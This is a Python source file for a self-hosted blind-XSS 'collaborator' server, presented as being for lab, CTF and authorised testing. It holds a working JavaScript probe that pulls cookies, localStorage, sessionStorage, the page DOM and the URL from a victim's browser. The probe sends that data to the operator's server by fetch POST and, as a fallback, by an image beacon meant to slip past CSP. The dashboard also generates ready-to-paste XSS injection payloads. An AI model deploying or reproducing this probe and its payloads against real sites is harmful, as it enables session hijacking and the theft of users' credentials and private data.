#!/usr/bin/env python3
"""
XSS Collaborator — a self-hosted out-of-band (OOB) / blind-XSS catcher for lab use.

A lightweight, dependency-free alternative to Burp Collaborator focused on XSS:
  * serves injectable JavaScript probes
  * records every callback (URL, cookies, DOM, referrer, UA, IP, custom data)
  * logs ANY HTTP hit to a unique path/subdomain for pure OOB detection
  * ships a password-protected dashboard to review captured interactions

Only the Python 3 standard library is used, so it runs anywhere with:
    python server.py            (or on Windows:  py server.py)

AUTHORIZED USE ONLY. Intended for security training labs, CTFs, and testing
systems you own or are explicitly permitted to assess.
"""

import argparse
import base64
import html
import json
import os
import secrets
import sqlite3
import sys
import threading
import time
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

# --------------------------------------------------------------------------- #
# Configuration (override with CLI args or environment variables)
# --------------------------------------------------------------------------- #
DEFAULT_HOST = os.environ.get("XSS_HOST", "0.0.0.0")
# Most cloud hosts (Render, Railway, Fly, Heroku, Codespaces, ...) inject the
# port to bind on as $PORT. Honor it, then XSS_PORT, then a local default.
DEFAULT_PORT = int(os.environ.get("PORT", os.environ.get("XSS_PORT", "8000")))
DEFAULT_DB = os.environ.get("XSS_DB", "events.db")
# Public URL the victim's browser can reach (e.g. an ngrok/VPS address).
# Used when generating payloads in the dashboard.
DEFAULT_PUBLIC_URL = os.environ.get("XSS_PUBLIC_URL", "")
# Dashboard credentials. Change these before deploying anywhere reachable.
ADMIN_USER = os.environ.get("XSS_USER", "admin")
ADMIN_PASS = os.environ.get("XSS_PASS", "")  # auto-generated if empty
# Shareable access key: open the dashboard with  /?key=<this>  — no login box.
# Defaults to the dashboard password when left empty.
ACCESS_KEY = os.environ.get("XSS_KEY", "")

DB_LOCK = threading.Lock()


# --------------------------------------------------------------------------- #
# Storage
# --------------------------------------------------------------------------- #
def init_db(path):
    conn = sqlite3.connect(path, check_same_thread=False)
    conn.execute(
        """
        CREATE TABLE IF NOT EXISTS events (
            id          INTEGER PRIMARY KEY AUTOINCREMENT,
            ts          TEXT,
            kind        TEXT,     -- 'xss' (payload fired) or 'oob' (raw hit)
            probe       TEXT,     -- identifier from the path, if any
            ip          TEXT,
            method      TEXT,
            path        TEXT,
            user_agent  TEXT,
            referer     TEXT,
            location    TEXT,
            cookies     TEXT,
            origin      TEXT,
            dom         TEXT,
            storage     TEXT,
            extra       TEXT
        )
        """
    )
    conn.commit()
    return conn


def save_event(conn, **f):
    with DB_LOCK:
        conn.execute(
            """INSERT INTO events
               (ts,kind,probe,ip,method,path,user_agent,referer,location,
                cookies,origin,dom,storage,extra)
               VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?)""",
            (
                datetime.now(timezone.utc).isoformat(timespec="seconds"),
                f.get("kind", "oob"),
                f.get("probe", ""),
                f.get("ip", ""),
                f.get("method", ""),
                f.get("path", ""),
                f.get("user_agent", ""),
                f.get("referer", ""),
                f.get("location", ""),
                f.get("cookies", ""),
                f.get("origin", ""),
                f.get("dom", ""),
                f.get("storage", ""),
                f.get("extra", ""),
            ),
        )
        conn.commit()


def fetch_events(conn, limit=500):
    with DB_LOCK:
        cur = conn.execute(
            "SELECT * FROM events ORDER BY id DESC LIMIT ?", (limit,)
        )
        cols = [c[0] for c in cur.description]
        return [dict(zip(cols, row)) for row in cur.fetchall()]


def clear_events(conn):
    with DB_LOCK:
        conn.execute("DELETE FROM events")
        conn.commit()


# --------------------------------------------------------------------------- #
# The JavaScript probe served to victims
# --------------------------------------------------------------------------- #
PROBE_JS = r"""/* XSS Collaborator probe */
(function () {
  try {
    var base = "__BASE__";
    var probe = "__PROBE__";
    function snap() {
      try { return document.documentElement.outerHTML.slice(0, 50000); }
      catch (e) { return "<dom unavailable: " + e + ">"; }
    }
    function dumpStore(s) {
      var o = {};
      try { for (var i = 0; i < s.length; i++) { var k = s.key(i); o[k] = s.getItem(k); } }
      catch (e) { o = {error: String(e)}; }
      return o;
    }
    var data = {
      probe: probe,
      location: location.href,
      cookies: document.cookie,
      referrer: document.referrer,
      origin: location.origin,
      userAgent: navigator.userAgent,
      dom: snap(),
      localStorage: dumpStore(window.localStorage),
      sessionStorage: dumpStore(window.sessionStorage),
      screen: screen.width + "x" + screen.height,
      time: new Date().toString()
    };
    var payload = JSON.stringify(data);
    // Primary channel: fetch POST.
    if (window.fetch) {
      fetch(base + "/x", {
        method: "POST",
        mode: "no-cors",
        headers: {"Content-Type": "text/plain"},
        body: payload
      }).catch(fallback);
    } else {
      fallback();
    }
    // Fallback channel: smuggle a trimmed report through an image GET so it
    // survives strict CSP / no-fetch environments.
    function fallback() {
      try {
        var trimmed = JSON.stringify({
          probe: probe, location: data.location, cookies: data.cookies,
          referrer: data.referrer, userAgent: data.userAgent
        });
        var img = new Image();
        img.src = base + "/x?p=" + probe + "&d=" + encodeURIComponent(trimmed);
      } catch (e) {}
    }
  } catch (e) { /* stay silent on the victim side */ }
})();
"""


# --------------------------------------------------------------------------- #
# Dashboard
# --------------------------------------------------------------------------- #
DASHBOARD_HTML = r"""<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>XSS Collaborator</title>
<style>
  :root { color-scheme: dark; }
  * { box-sizing: border-box; }
  body { margin:0; font:14px/1.5 ui-monospace,Menlo,Consolas,monospace;
         background:#0d1117; color:#c9d1d9; }
  header { padding:14px 20px; background:#161b22; border-bottom:1px solid #30363d;
           display:flex; align-items:center; gap:16px; flex-wrap:wrap; }
  header h1 { font-size:16px; margin:0; color:#58a6ff; }
  header .sp { flex:1; }
  button { background:#21262d; color:#c9d1d9; border:1px solid #30363d;
           border-radius:6px; padding:6px 12px; cursor:pointer; font:inherit; }
  button:hover { background:#30363d; }
  button.danger { border-color:#f85149; color:#f85149; }
  .wrap { padding:20px; }
  .gen { background:#161b22; border:1px solid #30363d; border-radius:8px;
         padding:16px; margin-bottom:20px; }
  .gen label { display:block; margin:8px 0 4px; color:#8b949e; }
  .gen input { width:100%; background:#0d1117; color:#c9d1d9;
               border:1px solid #30363d; border-radius:6px; padding:8px; font:inherit; }
  .gen pre { background:#0d1117; border:1px solid #30363d; border-radius:6px;
             padding:10px; overflow:auto; white-space:pre-wrap; word-break:break-all; }
  .count { color:#8b949e; }
  .ev { background:#161b22; border:1px solid #30363d; border-radius:8px;
        margin-bottom:12px; overflow:hidden; }
  .ev summary { cursor:pointer; padding:10px 14px; list-style:none;
                display:flex; gap:12px; align-items:center; flex-wrap:wrap; }
  .ev summary::-webkit-details-marker { display:none; }
  .tag { font-size:11px; padding:2px 8px; border-radius:10px; }
  .tag.xss { background:#1f6feb33; color:#58a6ff; border:1px solid #1f6feb; }
  .tag.oob { background:#8957e533; color:#bc8cff; border:1px solid #8957e5; }
  .ev .meta { color:#8b949e; }
  .ev .body { padding:0 14px 14px; }
  .ev .body div { margin:6px 0; }
  .ev .k { color:#8b949e; display:inline-block; min-width:90px; }
  .ev pre { background:#0d1117; border:1px solid #30363d; border-radius:6px;
            padding:10px; max-height:320px; overflow:auto; white-space:pre-wrap;
            word-break:break-all; margin:4px 0; }
  code.hl { color:#7ee787; word-break:break-all; }
  a { color:#58a6ff; }
</style>
</head>
<body>
<header>
  <h1>&#9888; XSS Collaborator</h1>
  <span class="count" id="count"></span>
  <span class="sp"></span>
  <label style="color:#8b949e">auto-refresh
    <input type="checkbox" id="auto" checked></label>
  <button onclick="load()">Refresh</button>
  <button class="danger" onclick="wipe()">Clear all</button>
</header>
<div class="wrap">
  <div class="gen">
    <strong style="color:#58a6ff">Payload generator</strong>
    <label>Public base URL (where victims can reach this server)</label>
    <input id="base" placeholder="https://your-host.example  or  http://127.0.0.1:8000"
           oninput="gen()">
    <label>Probe name (optional label to tell injections apart)</label>
    <input id="probe" placeholder="login-form" oninput="gen()">
    <label>Copy-paste payloads</label>
    <pre id="payloads"></pre>
  </div>
  <div id="events"></div>
</div>
<script>
function esc(s){ return (s||"").replace(/[&<>]/g, c=>({'&':'&amp;','<':'&lt;','>':'&gt;'}[c])); }
function gen(){
  var b=(document.getElementById('base').value||'http://127.0.0.1:8000').replace(/\/+$/,'');
  var p=document.getElementById('probe').value||'probe';
  var js=b+'/c/'+encodeURIComponent(p)+'.js';
  var items=[
    '<script src="'+js+'"><\/script>',
    '"><script src="'+js+'"><\/script>',
    "'><script src=\""+js+"\"><\/script>",
    '<img src=x onerror="s=document.createElement(\'script\');s.src=\''+js+'\';document.body.appendChild(s)">',
    '<svg onload="s=document.createElement(\'script\');s.src=\''+js+'\';document.body.appendChild(s)">',
    'javascript:eval(atob(\''+btoa("var s=document.createElement('script');s.src='"+js+"';document.body.appendChild(s)")+'\'))',
    'OOB-only ping (blind detection):  '+b+'/'+encodeURIComponent(p)
  ];
  document.getElementById('payloads').textContent=items.join('\n\n');
}
async function load(){
  var r=await fetch('api/events'); var evs=await r.json();
  document.getElementById('count').textContent=evs.length+' interaction(s)';
  var out='';
  for(const e of evs){
    var kind=e.kind==='xss'?'xss':'oob';
    out+='<details class="ev"'+(evs.indexOf(e)<2?' open':'')+'>';
    out+='<summary><span class="tag '+kind+'">'+kind.toUpperCase()+'</span>';
    out+='<span>'+esc(e.probe||e.path)+'</span>';
    out+='<span class="meta">'+esc(e.ip)+' &middot; '+esc(e.ts)+'</span></summary>';
    out+='<div class="body">';
    if(e.location) out+='<div><span class="k">location</span><code class="hl">'+esc(e.location)+'</code></div>';
    if(e.cookies)  out+='<div><span class="k">cookies</span><code class="hl">'+esc(e.cookies)+'</code></div>';
    if(e.origin)   out+='<div><span class="k">origin</span>'+esc(e.origin)+'</div>';
    if(e.referer)  out+='<div><span class="k">referer</span>'+esc(e.referer)+'</div>';
    out+='<div><span class="k">method</span>'+esc(e.method)+' '+esc(e.path)+'</div>';
    if(e.user_agent) out+='<div><span class="k">user-agent</span>'+esc(e.user_agent)+'</div>';
    if(e.storage && e.storage!=='{}') out+='<div><span class="k">storage</span><pre>'+esc(e.storage)+'</pre></div>';
    if(e.dom)  out+='<div><span class="k">DOM</span><pre>'+esc(e.dom)+'</pre></div>';
    if(e.extra) out+='<div><span class="k">raw</span><pre>'+esc(e.extra)+'</pre></div>';
    out+='</div></details>';
  }
  document.getElementById('events').innerHTML=out||'<p class="count">No interactions yet. Inject a payload and wait for a callback.</p>';
}
async function wipe(){ if(confirm('Delete all captured interactions?')){ await fetch('api/clear',{method:'POST'}); load(); } }
gen(); load();
setInterval(()=>{ if(document.getElementById('auto').checked) load(); }, 4000);
</script>
</body>
</html>
"""


# --------------------------------------------------------------------------- #
# HTTP handler
# --------------------------------------------------------------------------- #
class Handler(BaseHTTPRequestHandler):
    server_version = "XSSCollab/1.0"

    # Silence default stderr logging; we keep our own records.
    def log_message(self, fmt, *args):
        pass

    # ---- helpers -------------------------------------------------------- #
    def client_ip(self):
        xff = self.headers.get("X-Forwarded-For")
        if xff:
            return xff.split(",")[0].strip()
        return self.client_address[0]

    def key_in_query(self):
        """True if a valid access key is supplied as ?key=... in the URL."""
        key = self.server.access_key
        if not key:
            return False
        given = parse_qs(urlparse(self.path).query).get("key", [""])[0]
        # A query string decodes "+" to a space, so keys that contain "+"
        # (e.g. base64-style values Render generates) still match whether the
        # link was URL-encoded or pasted raw.
        candidates = {given, given.replace(" ", "+")}
        return any(secrets.compare_digest(c, key) for c in candidates)

    def key_in_cookie(self):
        key = self.server.access_key
        if not key:
            return False
        for part in self.headers.get("Cookie", "").split(";"):
            if "=" in part:
                k, v = part.strip().split("=", 1)
                if k == "xsskey" and secrets.compare_digest(v, key):
                    return True
        return False

    def authed(self):
        # Any of three ways: shareable ?key= link, its session cookie, or
        # standard HTTP Basic credentials.
        if self.key_in_query() or self.key_in_cookie():
            return True
        expected = "Basic " + base64.b64encode(
            f"{self.server.admin_user}:{self.server.admin_pass}".encode()
        ).decode()
        got = self.headers.get("Authorization", "")
        return secrets.compare_digest(got, expected)

    def require_auth(self):
        if self.authed():
            return True
        self.send_response(401)
        self.send_header("WWW-Authenticate", 'Basic realm="XSS Collaborator"')
        self.end_headers()
        self.wfile.write(b"Authentication required")
        return False

    def send(self, code, body, ctype="text/html; charset=utf-8", extra=None):
        if isinstance(body, str):
            body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", "*")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    # ---- request dispatch ---------------------------------------------- #
    def handle_request(self, method):
        parsed = urlparse(self.path)
        path = parsed.path
        qs = parse_qs(parsed.query)
        conn = self.server.db

        # Dashboard (protected).
        if path in ("/", "/dashboard"):
            if not self.require_auth():
                return
            extra = {}
            # Persist a key-based login in a cookie so the dashboard's
            # background fetches stay authorized without the ?key in every URL.
            if self.key_in_query():
                extra["Set-Cookie"] = (
                    f"xsskey={self.server.access_key}; Path=/; "
                    "HttpOnly; SameSite=Strict"
                )
            return self.send(200, DASHBOARD_HTML, extra=extra)

        if path == "/api/events":
            if not self.require_auth():
                return
            return self.send(
                200, json.dumps(fetch_events(conn)),
                ctype="application/json",
            )

        if path == "/api/clear":
            if not self.require_auth():
                return
            clear_events(conn)
            return self.send(200, '{"ok":true}', ctype="application/json")

        # Probe script:  /c/<name>.js  or  /probe.js
        if path.startswith("/c/") and path.endswith(".js"):
            probe = path[3:-3]
            base_url = self.public_base()
            js = PROBE_JS.replace("__BASE__", base_url).replace("__PROBE__", probe)
            return self.send(200, js, ctype="application/javascript")
        if path == "/probe.js":
            base_url = self.public_base()
            js = PROBE_JS.replace("__BASE__", base_url).replace("__PROBE__", "probe")
            return self.send(200, js, ctype="application/javascript")

        # Collection endpoint — where fired probes report back.
        if path == "/x":
            return self.collect(method, qs)

        # Everything else is treated as a blind OOB ping (Collaborator-style).
        # A unique path/subdomain injected into a target will land here.
        save_event(
            conn,
            kind="oob",
            probe=path.strip("/"),
            ip=self.client_ip(),
            method=method,
            path=self.path,
            user_agent=self.headers.get("User-Agent", ""),
            referer=self.headers.get("Referer", ""),
            extra="query=" + json.dumps(qs) if qs else "",
        )
        # 1x1 transparent GIF, so <img>/beacon injections render cleanly.
        gif = base64.b64decode(
            "R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7"
        )
        return self.send(200, gif, ctype="image/gif")

    def collect(self, method, qs):
        conn = self.server.db
        body = ""
        if method == "POST":
            length = int(self.headers.get("Content-Length", 0) or 0)
            if length:
                body = self.rfile.read(length).decode("utf-8", "replace")

        data = {}
        if body:
            try:
                data = json.loads(body)
            except Exception:
                data = {}
        # GET fallback channel (image beacon).
        if not data and qs:
            if "d" in qs:
                try:
                    data = json.loads(qs["d"][0])
                except Exception:
                    data = {}
            data.setdefault("probe", qs.get("p", [""])[0])

        storage = {}
        if isinstance(data.get("localStorage"), dict) and data["localStorage"]:
            storage["localStorage"] = data["localStorage"]
        if isinstance(data.get("sessionStorage"), dict) and data["sessionStorage"]:
            storage["sessionStorage"] = data["sessionStorage"]

        save_event(
            conn,
            kind="xss",
            probe=str(data.get("probe", "")),
            ip=self.client_ip(),
            method=method,
            path=self.path,
            user_agent=str(data.get("userAgent") or self.headers.get("User-Agent", "")),
            referer=str(data.get("referrer") or self.headers.get("Referer", "")),
            location=str(data.get("location", "")),
            cookies=str(data.get("cookies", "")),
            origin=str(data.get("origin", "")),
            dom=str(data.get("dom", "")),
            storage=json.dumps(storage, ensure_ascii=False) if storage else "",
            extra="" if data else (body or json.dumps(qs)),
        )
        return self.send(200, "", ctype="image/gif")

    def public_base(self):
        # Prefer the configured public URL; otherwise reflect the Host header
        # so payloads served over ngrok/VPS point back correctly.
        if self.server.public_url:
            return self.server.public_url.rstrip("/")
        host = self.headers.get("Host", f"127.0.0.1:{self.server.server_address[1]}")
        scheme = "https" if self.headers.get("X-Forwarded-Proto") == "https" else "http"
        return f"{scheme}://{host}"

    def do_GET(self):
        self.handle_request("GET")

    def do_POST(self):
        self.handle_request("POST")

    def do_HEAD(self):
        self.handle_request("GET")


# --------------------------------------------------------------------------- #
# Entry point
# --------------------------------------------------------------------------- #
def main():
    ap = argparse.ArgumentParser(description="Self-hosted XSS collaborator (lab use).")
    ap.add_argument("--host", default=DEFAULT_HOST)
    ap.add_argument("--port", type=int, default=DEFAULT_PORT)
    ap.add_argument("--db", default=DEFAULT_DB)
    ap.add_argument("--public-url", default=DEFAULT_PUBLIC_URL,
                    help="Public URL victims reach (used in generated payloads).")
    ap.add_argument("--user", default=ADMIN_USER)
    ap.add_argument("--password", default=ADMIN_PASS)
    ap.add_argument("--key", default=ACCESS_KEY,
                    help="Shareable access key for /?key=<...> links "
                         "(defaults to the dashboard password).")
    args = ap.parse_args()

    # Flush the startup banner immediately so hosted-platform logs (Render,
    # Railway, ...) show the generated credentials instead of buffering them.
    try:
        sys.stdout.reconfigure(line_buffering=True)
    except Exception:
        pass

    password = args.password or secrets.token_urlsafe(12)
    generated = not args.password
    access_key = args.key or password

    httpd = ThreadingHTTPServer((args.host, args.port), Handler)
    httpd.db = init_db(args.db)
    httpd.public_url = args.public_url
    httpd.admin_pass = password
    httpd.admin_user = args.user
    httpd.access_key = access_key

    print("=" * 60)
    print("  XSS Collaborator  —  authorized lab use only")
    print("=" * 60)
    print(f"  Dashboard : http://{args.host}:{args.port}/")
    print(f"  Login     : {args.user} / {password}")
    print(f"  Share link: http://{args.host}:{args.port}/?key={access_key}")
    if generated:
        print("              (random password — set --password or XSS_PASS to fix it)")
    if args.public_url:
        print(f"  Public URL: {args.public_url}")
    else:
        print("  Public URL: (auto from Host header — set --public-url for ngrok/VPS)")
    print(f"  Database  : {os.path.abspath(args.db)}")
    print("=" * 60)
    print("  Ctrl+C to stop.")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\nStopped.")


if __name__ == "__main__":
    main()
